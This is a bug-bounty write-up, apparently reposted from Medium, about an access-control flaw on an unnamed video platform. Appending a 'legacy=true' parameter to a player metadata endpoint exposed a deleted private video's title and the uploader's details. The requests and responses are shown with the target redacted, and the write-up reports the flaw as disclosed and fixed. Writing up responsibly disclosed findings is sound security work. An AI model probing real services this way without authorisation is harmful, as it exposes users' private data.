# Hunting Ghost Data

- **Source URL:** https://medium.com/@boss24ok/hunting-ghost-data-the-story-behind-a-legacy-flag-nobody-noticed-a94df56692f6
- **Fetched from:** https://medium.com/feed/@boss24ok
- **Fetched:** 2026-12-18
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/15052 (id 15052)
- **Method:** medium-rss-content readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
#### Same Path, One parameter ; Data still unerased

#### okBoss, signing in. . .

A beginner-friendly writeup, if you can read an HTTP request, you can follow every step here. Reported to a large video-sharing platform, since fixed; platform details redacted for ethical reasons.

Every hunter knows the UI is just a mask for the API. The screen said the video was deleted. The page wasn’t lying, it just didn’t know what the API was still willing to say.

Hunt Begins, I opened a deleted video.

HTTP Request

GET /video/\<id>

Host: www.\<target>.com

The front end did its job:

*“Video has been deleted This video is no longer available”*

So I opened Burp’s HTTP history, the log of every request the page made behind that screen and started reading what the player was actually talking to. It wasn’t talking to one host. It was talking to several.

#### **Two 404s**

The player’s own object path, on the second host.

HTTP Request

GET /video/\<id>.json

Host: player.\<target>.com

HTTP Response

HTTP/2 404 Not Found

{ "error": { "code": "404", "type": "not\_found", "message": "Coming soon..." } }

”*Coming soon…*” caught my attention. Either this server didn’t know the video was gone, or I wasn’t asking the right way.

Same host, different path. The player also called a metadata endpoint, so I tried that one too.

HTTP Request

GET /metadata/video/\<id>.json

Host: player.\<target>.com

HTTP Response

HTTP/2 404 Not Found

404 again. Two dead ends, but I now knew two things. The endpoint existed in some form, and something upstream was deciding what to serve me.

I went back through the proxy history. This time it wasn’t a path that caught my attention, it was a query string, and it kept showing up on the player’s own requests.

*“?legacy=true”,* legacy is a confession in a query string: older code, still running, untouched for years. I didn’t fuzz or invent this parameter. The app handed it to me.

Now First try, on the front-end URL.

HTTP Request

GET /video/\<id>?legacy=true

Host: www.\<target>.com

Nothing changed. Same deleted page. Then the metadata endpoint that had just 404'd.

HTTP Request

GET /metadata/video/\<id>.json?legacy=true

Host: player.\<target>.com

HTTP Response

HTTP/2 200 OK

X-\<redacted>-Metadata-Cache: miss


{

"error": {

"title": "Content deleted.",

"status\_code": 410

},

"duration": \<redacted>,

"title": "\<redacted>",

"private": true,

"is\_password\_protected": false,

"owner": {

"username": "\<redacted>",

"screenname": "\<redacted>",

"url": "\<redacted>",

"type": "partner",

"country": "FR",

"created\_time": 1120582844

}

}

Same host. Same path. One parameter. 200 OK on a deleted, private video, no account needed. The error says the content is gone. The same object hands over its title, its runtime, and the uploader’s handle, profile, country and join date. “private”: true sitting inside a 200. The cache header is the second confession. miss means no stale copy was lying around. The server went and looked, live, for something the modern path says doesn’t exist.

**Timeline**

Feb 08, 2026 — Reported

Feb 08, 2026 — Acknowledged, under review

Feb 09, 2026 — Triaged as Improper Access Control

Feb 23, 2026 — Accepted

Feb 23, 2026 — Bounty rewarded

Legacy paths are supposed to stay in step with the modern ones. They rarely do, and that gap is where the interesting findings live.

okBoss, signing off . . . Curiosity is the ultimate exploit. Remember that !

[Hunting Ghost Data: The Story Behind a Legacy Flag Nobody Noticed](https://infosecwriteups.com/hunting-ghost-data-the-story-behind-a-legacy-flag-nobody-noticed-a94df56692f6) was originally published in [InfoSec Write-ups](https://infosecwriteups.com) on Medium, where people are continuing the conversation by highlighting and responding to this story.
